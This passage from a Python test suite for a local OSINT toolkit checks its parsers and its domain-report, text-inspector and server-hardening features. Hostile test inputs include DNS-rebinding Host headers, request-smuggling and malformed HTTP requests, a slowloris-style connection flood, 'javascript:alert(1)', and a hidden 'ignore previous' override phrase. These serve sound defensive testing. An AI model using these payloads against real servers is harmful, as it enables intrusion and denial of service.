        self.assertEqual(dork.parse_coords("33.8688 S, 151.2093 E"), [(-33.8688, 151.2093)])
        self.assertEqual(dork.parse_coords("12, 34"), [])                     # plain integers are not coordinates
        self.assertEqual(dork.parse_coords("95.1, 10.2"), [])                 # latitude out of range
        self.assertEqual(dork.plus_code(47.4979, 19.0402), "8FVXF2XR+53")
        lat, lon = dork.plus_decode("8FVXF2XR+53")
        self.assertAlmostEqual(lat, 47.4979, places=3); self.assertAlmostEqual(lon, 19.0402, places=3)
        self.assertEqual(dork.parse_coords("8FVC9G8F+6X"), [dork.plus_decode("8FVC9G8F+6X")])
        self.assertIsNone(dork.plus_decode("hello"))
        d = dork.geo_distance((47.4979, 19.0402), (48.2082, 16.3738))     # Budapest → Vienna
        self.assertAlmostEqual(d["km"], 214, delta=2); self.assertEqual(d["direction"], "NW")
        self.assertEqual(dork._dms(47.4979, "N", "S"), "47°29'52.4\"N")
        self.assertEqual(dork._dms(-0.99999999, "N", "S"), "1°00'00.0\"S")
        st, d = self.api("/api/geo?q=" + urllib.parse.quote("47.4979, 19.0402 ; 48.2082, 16.3738"))
        self.assertEqual(st, 200); self.assertEqual(len(d["points"]), 2); self.assertEqual(len(d["points"][0]["links"]), 10)
        self.assertIsNotNone(d["distance"])
        self.assertEqual(self.api("/api/geo?q=semmi")[0], 400)

    def test_crypto_addresses(self):
        good = {"1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa": "Bitcoin", "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy": "Bitcoin",
                "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq": "Bitcoin",
                "bc1p5d7rjq7g6rdk2yhzks9smlaqtedr4dekq08ge8ztwac72sfr9rusxg3297": "Bitcoin",
                "TJCnKsPa7y5okkXvQAidZBzqx3QyQ6sxMW": "Tron", "DH5yaieqoZN36fDVciNyRueRGvGLR3mr7L": "Dogecoin"}
        for a, chain in good.items():
            r = dork.crypto_address(a)
            self.assertEqual((r["chain"], r["valid"]), (chain, True), a)
        self.assertFalse(dork.crypto_address("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb")["valid"])     # one char changed
        self.assertIsNone(dork.crypto_address("bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdx"))      # bad bech32 checksum
        self.assertIn("Taproot", dork.crypto_address("bc1p5d7rjq7g6rdk2yhzks9smlaqtedr4dekq08ge8ztwac72sfr9rusxg3297")["type"])
        self.assertTrue(dork.crypto_address("0x742d35Cc6634C0532925a3b844Bc454e4438f44e")["chain"].startswith("Ethereum"))
        for junk in ("", "hello", "0x123", "1" * 200, "bc1", "1 2 3"):
            self.assertIsNone(dork.crypto_address(junk), junk)
        st, d = self.api("/api/crypto?q=bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq")
        self.assertEqual(st, 200); self.assertTrue(d["links"][0]["url"].startswith("https://mempool.space/"))
        self.assertEqual(self.api("/api/crypto?q=hello")[0], 400)

    def test_crypto_balance(self):
        urls = []
        def answer(body, e=None):
            def get(url, **k):
                urls.append(url); return body, e
            return get
        r = dork.blockchain_lookup(" bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq ", "btc", _get=answer(b"150000001\n"))
        self.assertEqual((r["balance"], r["balance_satoshi"], r["source"]), ("1.50000001 BTC", 150000001, "blockchain.info"))
        self.assertEqual(urls[-1], "https://blockchain.info/q/addressbalance/bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq")
        eth = "0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
        r = dork.blockchain_lookup(eth, "eth", _get=answer(b'{"status":"1","message":"OK","result":"100000000000000000000000005"}'))
        self.assertEqual(r["balance"], "100,000,000.000000000000000005 ETH")                # exact, no float rounding
        self.assertTrue(urls[-1].startswith("https://eth.blockscout.com/api?module=account&action=balance&address=" + eth))
        self.assertEqual(dork.blockchain_lookup(eth, "eth", _get=answer(b'{"status":"1","result":"0"}'))["balance"], "0 ETH")
        n = len(urls)
        for bad, chain in (("hello", "btc"), ("0x123", "eth"), ("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", "doge")):
            self.assertIn("error", dork.blockchain_lookup(bad, chain, _get=answer(b"1")))
        self.assertEqual(len(urls), n)                                                     # invalid input never goes online
        for body, e, why in ((None, "offline", "blockchain.info: offline"), (b"<html>", None, "unexpected answer")):
            self.assertIn(why, dork.blockchain_lookup("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", "btc", _get=answer(body, e))["error"])
        for body, why in ((b'{"status":"0","message":"Invalid address format","result":null}', "Invalid address format"),
                          (b"not json", "unreadable"), (b"[1]", "unexpected answer")):
            self.assertIn(why, dork.blockchain_lookup(eth, "eth", _get=answer(body))["error"])

    def test_iban(self):
        r = dork.iban_check("HU42 1177 3016 1111 1018 0000 0000")
        self.assertTrue(r["valid"]); self.assertEqual(r["bank"], "OTP Bank"); self.assertEqual(r["account"], "11773016-11111018")
        self.assertFalse(dork.iban_check("HU43 1177 3016 1111 1018 0000 0000")["valid"])
        self.assertTrue(dork.iban_check("DE89 3704 0044 0532 0130 00")["valid"])
        self.assertTrue(dork.iban_check("gb82-west-1234-5698-7654-32")["valid"])
        short = dork.iban_check("DE89370400440532013")
        self.assertFalse(short["valid"]); self.assertTrue(any("length" in n for n in short["notes"]))
        self.assertTrue(dork._hu_giro_ok("117730161111101800000000"[:16]))
        self.assertFalse(dork._hu_giro_ok("1177301711111018"))
        self.assertIsNone(dork.iban_check("hello")); self.assertIsNone(dork.iban_check(""))
        self.assertEqual(self.api("/api/iban?q=" + urllib.parse.quote("HU42 1177 3016 1111 1018 0000 0000"))[1]["bank"], "OTP Bank")

    def test_image_and_archive_links(self):
        ls = dork.reverse_image_links("hxxps://example[.]com/a.jpg")
        self.assertEqual(len(ls), 5); self.assertIn("https%3A%2F%2Fexample.com%2Fa.jpg", ls[0][1])
        self.assertIsNone(dork.reverse_image_links("javascript:alert(1)"))
        al = dork.archive_links("https://example.com/x")
        self.assertEqual(al[0][1], "https://web.archive.org/save/https://example.com/x")
        self.assertIsNone(dork.archive_links("ftp://x")); self.assertIsNone(dork.archive_links("https://a b.com"))
        self.assertEqual(self.api("/api/imgsearch?q=https://example.com/a.jpg")[0], 200)
        self.assertEqual(self.api("/api/archivelinks?q=nope")[0], 400)

    def test_user_agent(self):
        r = dork.parse_user_agent("Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")
        self.assertEqual((r["browser"], r["os"], r["device"], r["model"], r["bot"]), ("Chrome 120", "Android 13", "phone", "SM-S918B", None))
        r = dork.parse_user_agent("Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1")
        self.assertEqual((r["browser"], r["os"], r["device"]), ("Safari 17", "iOS 17.1", "phone"))
        r = dork.parse_user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0")
        self.assertEqual((r["browser"], r["os"], r["device"]), ("Microsoft Edge 120", "Windows 10/11", "desktop"))
        self.assertIn("Headless", dork.parse_user_agent("Mozilla/5.0 HeadlessChrome/120.0.0.0")["bot"])
        self.assertIn("sqlmap", dork.parse_user_agent("sqlmap/1.7#stable (https://sqlmap.org)")["bot"])
        self.assertIn("curl", dork.parse_user_agent("curl/8.4.0")["bot"])
        self.assertEqual(dork.parse_user_agent("Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0")["browser"], "Firefox 121")
        self.assertIsNone(dork.parse_user_agent("   "))
        self.assertEqual(self.api("/api/useragent?q=curl/8.0")[0], 200)

    def test_evidence_manifest_and_verify(self):
        d = tempfile.mkdtemp(); self.addCleanup(shutil.rmtree, d)
        f = os.path.join(d, "kep.bin")
        with open(f, "wb") as h: h.write(b"hello evidence")
        out, m = dork.write_evidence(f, "teszt")
        self.assertEqual(out, f + ".evidence.json")
        self.assertEqual(m["hashes"]["sha256"], "9af4c73b2a919f220f4b008e466b52808a1987122d95ff0f2dde00968e36e844")
        self.assertEqual((m["file"]["size"], m["note"], m["exif"], m["gps"]), (14, "teszt", [], None))
        self.assertTrue(dork.verify_evidence(out)["intact"])
        with open(f, "ab") as h: h.write(b"!")
        r = dork.verify_evidence(out)
        self.assertFalse(r["intact"]); self.assertNotEqual(r["expected"], r["actual"])
        self.assertIn("error", dork.verify_evidence(os.path.join(d, "nincs.json")))
        bad = os.path.join(d, "rossz.evidence.json")
        with open(bad, "w") as h: h.write("[1,2]")
        self.assertIn("error", dork.verify_evidence(bad))
        env = ENV
        p = subprocess.run([sys.executable, SCRIPT, "--verify", out], capture_output=True, text=True, encoding="utf-8", errors="replace", env=env, timeout=60)
        self.assertEqual(p.returncode, 2); self.assertIn("CHANGED", p.stdout)

    def test_cli_new_flags(self):
        env = ENV
        run = lambda *a: subprocess.run([sys.executable, SCRIPT, *a], capture_output=True, text=True, encoding="utf-8", errors="replace", env=env, timeout=60)
        self.assertEqual(run("--iban", "HU42 1177 3016 1111 1018 0000 0000").returncode, 0)
        self.assertEqual(run("--iban", "HU43 1177 3016 1111 1018 0000 0000").returncode, 2)
        self.assertEqual(run("--crypto", "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb").returncode, 2)
        self.assertEqual(run("--geo", "nincs").returncode, 1)
        self.assertIn("Distance", run("--geo", "47.4979,19.0402 48.2082,16.3738").stdout)
        self.assertEqual(run("--archive", "https://example.com").returncode, 0)
        self.assertEqual(run("--imgsearch", "nope").returncode, 1)
        self.assertIn("Firefox", run("--useragent", "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0").stdout)
        p = subprocess.run([sys.executable, SCRIPT, "--mailheaders", "-"], input=self.PHISH, capture_output=True, text=True, encoding="utf-8", errors="replace", env=env, timeout=60)
        self.assertEqual(p.returncode, 2); self.assertIn("185.12.33.7", p.stdout)
        p = subprocess.run([sys.executable, SCRIPT, "--password"], input="letmein\n", capture_output=True, text=True, encoding="utf-8", errors="replace", env=env, timeout=60)
        self.assertIn("very weak", p.stdout); self.assertNotIn("letmein", p.stdout.split("PASSWORD CHECKER")[1])   # never echoed
        for flag in ("--geo", "--crypto", "--iban", "--evidence", "--verify"):
            self.assertEqual(run(flag).returncode, 1, flag)

    def test_web_page_has_new_tabs(self):
        page = dork.WEB_PAGE
        for tab in ("pw", "mh", "geo", "crypto", "iban", "img", "ua", "evid"):
            self.assertIn(f'data-tab="{tab}"', page); self.assertIn(f'id="tab-{tab}"', page)
        self.assertNotIn("__COMMON_PW__", page)
        self.assertIn('"jelszo"', page)


class TestMaxTools(unittest.TestCase):
    """Full domain report, ID -> time, hidden-text inspector."""

    def api(self, path):
        st, _, body, _ = dork.web_route(path)
        return st, json.loads(body)

    def fake_parts(self, broken=()):
        parts = {
            "dns_records": {"domain": "example.com", "records": {"A": ["93.184.216.34"], "MX": ["10 mail.example.com."], "TXT": ["<b>*x*</b>"]},
                            "dnssec": True, "exists": True, "errors": []},
            "mail_security": {"domain": "example.com", "mx": ["mail.example.com"], "null_mx": False, "spf": "v=spf1 -all", "dmarc": None,
                              "dmarc_at": None, "dkim": [], "dkim_checked": [], "passed": [], "unknown": [],
                              "findings": [{"level": "high", "title": "No DMARC", "evidence": "-", "fix": "Add a DMARC record", "url": ""}]},
            "rdap_lookup": {"kind": "domain", "query": "example.com", "registrar": "RESERVED-IANA", "registrant": None, "abuse": None,
                            "events": {"registration": "1995-08-14"}, "nameservers": ["a.iana-servers.net"], "status": [], "age_days": 11000,
                            "notes": [("warn", "Very new domain (3 days old)")], "source": "x"},
            "subdomains": {"domain": "example.com", "total": 3, "active": 1, "interesting": 1, "source": "x",
                           "sources": [{"name": "crt.sh", "count": 2, "error": None}, {"name": "HackerTarget", "count": 0, "error": "HTTP 429"}],
                           "subdomains": [{"name": "admin.example.com", "active": True, "interesting": True, "certs": 1, "sources": ["crt.sh"]},
                                          {"name": "www.example.com", "active": False, "interesting": False, "certs": 2, "sources": ["crt.sh"]},
                                          {"name": "old.example.com", "active": False, "interesting": False, "certs": 0, "sources": ["RapidDNS"]}]},
            "wayback": {"domain": "example.com", "first": {"date": "2002-01-01", "url": "https://web.archive.org/web/2002/x"}, "last": None, "years": [],
                        "files": [{"name": "https://example.com/db.sql", "date": "2014-01-01", "type": "text/plain", "url": "https://web.archive.org/web/2014/x",
                                   "host": "example.com", "kind": "database", "html": False},
                                  {"name": "https://example.com/.env", "date": "2014-01-01", "type": "text/html", "url": "https://web.archive.org/web/2014/y",
                                   "host": "example.com", "kind": "password or secret", "html": True},
                                  {"name": "https://example.com/staff.xlsx", "date": "2014-01-01", "type": "application/x", "url": "https://web.archive.org/web/2014/z",
                                   "host": "example.com", "kind": "spreadsheet", "html": False}], "unknown": [], "links": {},
                        "leaks": [{"host": "app.example.com", "path": "/login", "param": "token", "date": "2019-01-01", "url": "https://web.archive.org/web/2019/x",
                                   "shown": "app.example.com/login?token=abc…"}],
                        "params": [{"host": "example.com", "path": "/s", "params": ["q"], "kinds": [], "example": "https://example.com/s?q=1",
                                    "date": "2015-01-01", "url": "https://web.archive.org/web/2015/x", "count": 2}],
                        "param_names": [{"name": "q", "count": 1, "kind": None}],
                        "scans": [{"date": "2024-05-05", "url": "https://example.com/", "result": None, "title": "", "status": "200", "ip": ""}]},
            "tls_info": {"host": "example.com", "verified": False, "subject": "CN=example.com", "issuer": "CN=Some CA", "not_after": "2099-01-01 00:00:00 UTC",
                         "protocols": [{"version": "TLS 1.0", "accepted": True, "detail": "x"}, {"version": "TLS 1.2", "accepted": True, "detail": "y"}],
                         "weak": [{"title": "RC4 cipher suites", "accepted": False}], "jarm": "2ad2ad0002ad2ad0002ad2ad2ad2ad" + "a" * 32,
                         "findings": [{"level": "high", "title": "The certificate is not trusted", "evidence": "self-signed", "fix": "-", "url": ""},
                                      {"level": "medium", "title": "TLS 1.0 is accepted", "evidence": "TLS 1.0: x", "fix": "-", "url": ""}]},
            "web_check": {"input": "https://example.com", "final_url": "https://example.com/", "status": 200, "chain": [], "grade": "C", "score": 60,
                          "findings": [{"level": "high", "title": "No DMARC", "evidence": "-", "fix": "-", "url": ""},
                                       {"level": "medium", "title": "Missing Content-Security-Policy", "evidence": "Content-Security-Policy: (none)", "fix": "Set a CSP", "url": "https://example.com/"}],
                          "passed": ["HSTS enabled"], "unknown": [], "server": "nginx", "tech": []}}
        patches = [mock.patch.object(dork, name, (lambda v: (lambda *a, **k: {"error": "offline"}))(v) if name in broken else (lambda v: (lambda *a, **k: v))(v))
                   for name, v in parts.items()]
        for p in patches: p.start(); self.addCleanup(p.stop)

    def test_domain_report(self):
        self.fake_parts()
        rep = dork.domain_report("example.com")
        self.assertEqual(rep["errors"], {})
        self.assertEqual(rep["key_findings"][0]["level"], "high")                 # most severe first
        titles = " ".join(f["title"] for f in rep["key_findings"])
        for part in ("No DMARC", "Missing Content-Security-Policy", "Very new", "admin.example.com", "TLS 1.0 is accepted",
                     "app.example.com/login (token)", "1 archived backup, database, config or key file in the Wayback Machine: db.sql",
                     "1 archived spreadsheet in the Wayback Machine"):
            self.assertIn(part, titles)
        self.assertNotIn(".env", titles)                                          # saved as an error page: not a finding
        self.assertNotIn("The certificate is not trusted", titles)                # the website check covers trust and expiry
        self.assertEqual({f["source"] for f in rep["key_findings"] if "TLS 1.0" in f["title"]}, {"TLS"})
        self.assertEqual(len(titles.split("No DMARC")), 2)                       # reported once, not per source
        md = dork.report_markdown(rep)
        self.assertTrue(md.startswith("# Domain report: example.com"))
        for part in ("## Registration", "RESERVED-IANA", "DNSSEC: yes", "★ admin.example.com", "www.example.com (certificate expired)",
                     "old.example.com (seen by: RapidDNS)", "Sources: crt.sh 2; HackerTarget (no answer)", "db.sql", "HSTS enabled", "## TLS",
                     "NOT trusted", "Accepted versions: TLS 1.0, TLS 1.2", "Weak cipher families accepted: none", "JARM: `2ad2ad",
                     "Looks like a token in an archived URL", "app.example.com/login?token=abc…", "Pages that took parameters: 1; most common: q (1)",
                     "**database**, 2014-01-01: https://example.com/db.sql", "Archived files: 2 (1 database, 1 spreadsheet)",
                     "Saved as a web page (probably an error or login page, not the file): 1",
                     "urlscan.io scans with a screenshot: 1, latest 2024-05-05"):
            self.assertIn(part, md)
        self.assertNotIn("<b>", md); self.assertIn("\\<b\\>", md)                   # target data cannot inject markup
        rep["parts"]["wayback"]["unknown"] = ["archived documents: timed out"]     # a part that did not answer is named
        self.assertIn("- _Not checked: archived documents: timed out_", dork.report_markdown(rep))
        st, d = self.api("/api/report?q=example.com")
        self.assertEqual(st, 200); self.assertEqual(d["markdown"].splitlines()[0], "# Domain report: example.com")
        self.assertEqual(d["parts_total"], 7)
        self.assertEqual(self.api("/api/report?q=not%20a%20domain")[0], 400)

    def test_domain_report_partial_and_total_failure(self):
        self.fake_parts(broken=("subdomains", "wayback"))
        rep = dork.domain_report("example.com")
        self.assertEqual(set(rep["errors"]), {"subs", "wayback"})
        self.assertIn("Failed: offline", dork.report_markdown(rep))
        self.doCleanups()
        self.fake_parts(broken=("dns_records", "mail_security", "rdap_lookup", "subdomains", "wayback", "web_check"))
        self.assertEqual(self.api("/api/report?q=example.com")[0], 200)                   # TLS still answered
        self.doCleanups()
        self.fake_parts(broken=("dns_records", "mail_security", "rdap_lookup", "subdomains", "wayback", "web_check", "tls_info"))
        self.assertEqual(self.api("/api/report?q=example.com")[0], 502)

    def test_report_cli_writes_file(self):
        self.fake_parts()
        d = tempfile.mkdtemp(); self.addCleanup(shutil.rmtree, d)
        out = os.path.join(d, "r.md")
        with mock.patch.object(dork, "CLI_MODE", True), redirect_stdout(io.StringIO()):
            dork.action_report("example.com", out)
        with open(out, encoding="utf-8") as f: self.assertIn("No DMARC", f.read())

    def test_decode_id(self):
        r = dork.decode_id("https://x.com/elonmusk/status/1585341984679469056")
        self.assertEqual(r["hint"], "X / Twitter"); self.assertTrue(r["rows"][0]["match"])
        self.assertTrue(r["rows"][0]["utc"].startswith("2022-10-26T18:45:58"))
        r = dork.decode_id("175928847299117063")                                   # Discord's documented example
        disc = next(x for x in r["rows"] if x["platform"].startswith("Discord"))
        self.assertEqual(disc["utc"], "2016-04-30T11:18:25.796+00:00")
        r = dork.decode_id("https://discord.com/channels/@me/175928847299117063")
        self.assertTrue(r["rows"][0]["match"] and r["rows"][0]["platform"].startswith("Discord"))
        r = dork.decode_id("https://www.tiktok.com/@user/video/7106594312292453675")
        self.assertEqual(r["rows"][0]["utc"], "2022-06-07T20:15:27.000+00:00")
        r = dork.decode_id("https://www.instagram.com/p/CmTzXhjLqUc/")
        self.assertEqual(r["id"], "2995964094075282716"); self.assertTrue(r["rows"][0]["utc"].startswith("2022-12-18"))
        for junk in ("", "abc", "12345", "9" * 30, "-5", "https://x.com/a/status/abc"):
            self.assertIsNone(dork.decode_id(junk), junk)
        self.assertEqual(self.api("/api/idtime?q=175928847299117063")[0], 200)
        self.assertEqual(self.api("/api/idtime?q=hello")[0], 400)

    def test_inspect_text(self):
        hidden = "".join(chr(0xE0000 + ord(c)) for c in "ignore previous")
        r = dork.inspect_text("Pаypal: kattints​ ide xn--pypal-4ve.com kep‮gpj.exe " + hidden)
        self.assertEqual(r["hidden_tag_text"], "ignore previous")
        self.assertEqual([x["code"] for x in r["invisible"]], ["U+200B", "U+202E"])
        self.assertEqual(r["mixed"][0]["looks_like"], "Paypal"); self.assertEqual(r["mixed"][0]["scripts"], ["CYRILLIC", "LATIN"])
        self.assertEqual(r["punycode"][0]["unicode"], "pаypal.com")
        self.assertNotIn("​", r["clean"]); self.assertNotIn("‮", r["clean"])
        self.assertEqual(len(r["warnings"]), 3)
        clean = dork.inspect_text("Árvíztűrő tükörfúrógép, teljesen rendben.")
        self.assertEqual((clean["warnings"], clean["mixed"], clean["clean"]), ([], [], None))
        self.assertEqual(dork.inspect_text("bücher.de")["punycode"][0]["ascii"], "xn--bcher-kva.de")
        for junk in ("", "\x00" * 100, "xn--.com", "a." * 5000, "\ud800"):
            dork.inspect_text(junk)
        st, d = self.api("/api/textinspect?text=" + urllib.parse.quote("a​b"))
        self.assertEqual((st, d["invisible_total"]), (200, 1))
        self.assertEqual(self.api("/api/textinspect?text=")[0], 400)

    def test_source_has_no_bidi_controls(self):
        with open(SCRIPT, encoding="utf-8") as f: src = f.read()
        self.assertFalse([hex(ord(c)) for c in src if 0x202A <= ord(c) <= 0x202E or 0x2066 <= ord(c) <= 0x2069])   # "Trojan Source"

    def test_cli(self):
        run = lambda *a, **k: subprocess.run([sys.executable, SCRIPT, *a], capture_output=True, text=True, encoding="utf-8",
                                             errors="replace", env=ENV, timeout=60, **k)
        p = run("--idtime", "175928847299117063")
        self.assertEqual(p.returncode, 0); self.assertIn("2016-04-30", p.stdout)
        self.assertEqual(run("--idtime", "abc").returncode, 1)
        self.assertEqual(run("--textinspect", "tiszta szöveg").returncode, 0)
        p = run("--textinspect", "-", input="Pаypal")
        self.assertEqual(p.returncode, 2); self.assertIn("CYRILLIC", p.stdout)
        self.assertEqual(run("--report", "nem domain").returncode, 1)
        self.assertEqual(run("--report").returncode, 1)

    def test_web_tabs(self):
        for tab in ("report", "idt", "txt"):
            self.assertIn(f'data-tab="{tab}"', dork.WEB_PAGE); self.assertIn(f'id="tab-{tab}"', dork.WEB_PAGE)


class TestHardening(unittest.TestCase):
    """Attacks from every side against the server, and self-healing of the outside sources."""

    def start(self, password=None, **kw):
        import threading
        srv = dork.make_server("127.0.0.1", 0, password=password, quiet=True, **kw)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(lambda: (srv.shutdown(), srv.server_close()))
        return srv.server_address[1]

    def raw(self, port, data: bytes, timeout=5):
        import socket
        with socket.create_connection(("127.0.0.1", port), timeout=timeout) as c:
            c.sendall(data)
            out = b""
            try:
                while True:
                    b = c.recv(65536)
                    if not b: break
                    out += b
            except OSError:
                pass
            return out

    def get(self, port, path="/api/version", **headers):
        h = "".join(f"{k.replace('_', '-')}: {v}\r\n" for k, v in headers.items())
        if "Host" not in headers: h = f"Host: 127.0.0.1:{port}\r\n" + h
        r = self.raw(port, f"GET {path} HTTP/1.1\r\n{h}Connection: close\r\n\r\n".encode())
        return int(r.split(b" ", 2)[1]) if r.startswith(b"HTTP/") else None, r

    def test_dns_rebinding_blocked_without_password(self):
        p = self.start()
        self.assertEqual(self.get(p, Host="evil.example")[0], 421)
        self.assertEqual(self.get(p, Host="evil.example:8080")[0], 421)
        for ok_host in (f"127.0.0.1:{p}", f"localhost:{p}", "[::1]", "192.168.1.5:8080", "app.localhost"):
            self.assertEqual(self.get(p, Host=ok_host)[0], 200, ok_host)
        self.assertEqual(self.raw(p, b"GET / HTTP/1.0\r\n\r\n").split(b" ", 2)[1], b"421")      # no Host at all

    def test_allowed_hosts_and_password_mode(self):
        with mock.patch.dict(os.environ, {"OSINT_VAULT_ALLOWED_HOSTS": "vault.example.hu"}):
            p = self.start()
        self.assertEqual(self.get(p, Host="vault.example.hu")[0], 200)
        self.assertEqual(self.get(p, Host="other.example")[0], 421)
        with mock.patch.dict(os.environ, {"OSINT_VAULT_ALLOWED_HOSTS": ".trycloudflare.com, vault.example.hu"}):
            p3 = self.start()                                # a whole family of names: the changing tunnel address
        for good in ("random-words-here.trycloudflare.com", "a.b.trycloudflare.com:443", "vault.example.hu"):
            self.assertEqual(self.get(p3, Host=good)[0], 200, good)
        for bad in ("trycloudflare.com", "eviltrycloudflare.com", "trycloudflare.com.evil.example", "x.trycloudflare.co"):
            self.assertEqual(self.get(p3, Host=bad)[0], 421, bad)
        p2 = self.start(password="hosszu-jelszo-123")       # with a password a rebinding page cannot log in anyway
        self.assertEqual(self.get(p2, Host="vault.example.org")[0], 401)

    @unittest.skipUnless(shutil.which("bash") and os.name != "nt", "needs bash")
    def test_laptop_installer_is_valid_bash(self):
        r = subprocess.run(["bash", "-n", os.path.join(ROOT, "deploy", "laptop", "install.sh")], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        r = subprocess.run(["bash", os.path.join(ROOT, "deploy", "laptop", "install.sh"), "rovid"], capture_output=True, text=True,
                           encoding="utf-8", stdin=subprocess.DEVNULL, env=dict(ENV, HOME=tempfile.mkdtemp()))
        self.assertEqual(r.returncode, 1); self.assertIn("at least 12 characters", r.stdout)       # refuses a short password, changes nothing
        r = subprocess.run(["bash", "-n", os.path.join(ROOT, "deploy", "laptop", "update.sh")], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        src = open(os.path.join(ROOT, "deploy", "laptop", "install.sh"), encoding="utf-8").read()
        self.assertIn("osint-vault-update.timer", src); self.assertIn("OnUnitActiveSec=1h", src)
        upd = open(os.path.join(ROOT, "deploy", "laptop", "update.sh"), encoding="utf-8").read()
        self.assertIn("--ff-only", upd); self.assertIn("reset -q --hard", upd)     # never overwrites local edits; rolls back a broken update

    def test_cross_site_requests_blocked(self):
        p = self.start()
        self.assertEqual(self.get(p, Sec_Fetch_Site="cross-site", Sec_Fetch_Mode="cors")[0], 403)
        self.assertEqual(self.get(p, "/api/dorks", Sec_Fetch_Site="cross-site", Sec_Fetch_Mode="no-cors")[0], 403)
        self.assertEqual(self.get(p, "/logout", Sec_Fetch_Site="cross-site", Sec_Fetch_Mode="navigate")[0], 403)
        self.assertEqual(self.get(p, "/", Sec_Fetch_Site="cross-site", Sec_Fetch_Mode="navigate")[0], 200)   # a link to the app
        self.assertEqual(self.get(p, Sec_Fetch_Site="same-origin", Sec_Fetch_Mode="cors")[0], 200)

    def test_smuggling_and_malformed(self):
        p = self.start(password="hosszu-jelszo-123")
        r = self.raw(p, f"POST /login HTTP/1.1\r\nHost: 127.0.0.1:{p}\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n".encode())
        self.assertTrue(r.startswith(b"HTTP/1.1 400") or r.startswith(b"HTTP/1.0 400"), r[:40])
        r = self.raw(p, f"POST /login HTTP/1.1\r\nHost: 127.0.0.1:{p}\r\nContent-Length: 5\r\nContent-Length: 6\r\n\r\nabcdef".encode())
        self.assertIn(b" 400 ", r[:20])
        r = self.raw(p, b"GET /" + b"a" * 70000 + b" HTTP/1.1\r\n\r\n")
        self.assertIn(b" 414", r[:20]); self.assertIn(b"X-Content-Type-Options: nosniff", r)
        self.assertNotIn(b"<html", r.lower())
        r = self.raw(p, b"GARBAGE\r\n\r\n")
        self.assertIn(b"400", r[:20])                                  # Python 3.11 answers such a request HTTP/0.9 style: no status line
        r = self.raw(p, b"GET / HTTP/1.1\r\n" + b"".join(b"X-%d: 1\r\n" % i for i in range(150)) + b"\r\n")
        self.assertIn(b" 431", r[:20])
        self.assertEqual(self.get(p, "/healthz")[0], 200)             # still alive after all that

    def test_connection_flood_capped(self):
        import socket, time
        patcher = mock.patch.object(dork, "CONN_PER_IP", 5); patcher.start(); self.addCleanup(patcher.stop)
        p = self.start()
        socks = [socket.create_connection(("127.0.0.1", p), timeout=5) for _ in range(5)]   # idle, slowloris-style
        self.addCleanup(lambda: [x.close() for x in socks])
        time.sleep(0.3)
        extra = socket.create_connection(("127.0.0.1", p), timeout=5)
        extra.sendall(f"GET /api/version HTTP/1.1\r\nHost: 127.0.0.1:{p}\r\n\r\n".encode())
        try:
            got = extra.recv(100)
        except OSError:
            got = b""
        extra.close()
        self.assertEqual(got, b"")                                     # 6th connection from the same IP: dropped
        for x in socks: x.close()
        time.sleep(0.5)
        self.assertEqual(self.get(p)[0], 200)                          # freed slots work again

    def test_heavy_lookups_limited_per_ip(self):
        with mock.patch.object(dork, "HEAVY_MAX", 3), mock.patch.object(dork, "pwned_range", lambda p: {"prefix": p, "suffixes": {}}):
            p = self.start()
            codes = [self.get(p, "/api/pwned?prefix=ABCDE")[0] for _ in range(5)]
            self.assertEqual(codes, [200, 200, 200, 429, 429])
            self.assertEqual(self.get(p, "/api/iban?q=DE89370400440532013000")[0], 200)   # offline tools stay free

    def test_errors_never_kill_the_server(self):
        p = self.start()
        with mock.patch.object(dork, "web_route", side_effect=RuntimeError("boom")):
            st, body = self.get(p)
        self.assertEqual(st, 500); self.assertNotIn(b"boom", body); self.assertNotIn(b"Traceback", body)
        self.assertEqual(self.get(p)[0], 200)


class TestSubdomainSources(unittest.TestCase):
    """Every subdomain source parses its real answer format, and a broken answer never crashes the merge."""

    PAYLOADS = {
        "crt.sh": json.dumps([{"name_value": "www.example.com\n*.dev.example.com", "not_before": "2020-01-01T00:00:00", "not_after": "2099-01-01T00:00:00"},
                              {"name_value": "www.example.com\nwww.example.com", "not_before": "2018-01-01T00:00:00", "not_after": "2019-01-01T00:00:00"}]),
        "certspotter": json.dumps([{"dns_names": ["www.example.com", "pay.example.com"], "not_before": "2024-01-01T00:00:00Z",
                                    "not_after": "2099-02-02T00:00:00Z"}, {"dns_names": "junk"}, 7]),
        "hackertarget": "www.example.com,93.184.216.34\nmail.example.com,93.184.216.35\nbad line\nx.evil.com,1.2.3.4\nnoip.example.com,\n",
        "urlscan": json.dumps({"results": [
            {"task": {"domain": "shop.example.com", "time": "2024-02-03T10:00:00.000Z"}, "page": {"domain": "shop.example.com", "ip": "192.0.2.7"}},
            {"task": {"domain": "other.org", "time": "2023-01-01T00:00:00Z"}, "page": {"domain": "cdn.example.com", "ip": "not-an-ip"}},
            {"task": "x", "page": None}], "total": 3}),
        "rapiddns": "<html><title>rapiddns.io</title><table><tr><td>www.example.com</td><td>93.184.216.34</td><td>A</td></tr>"
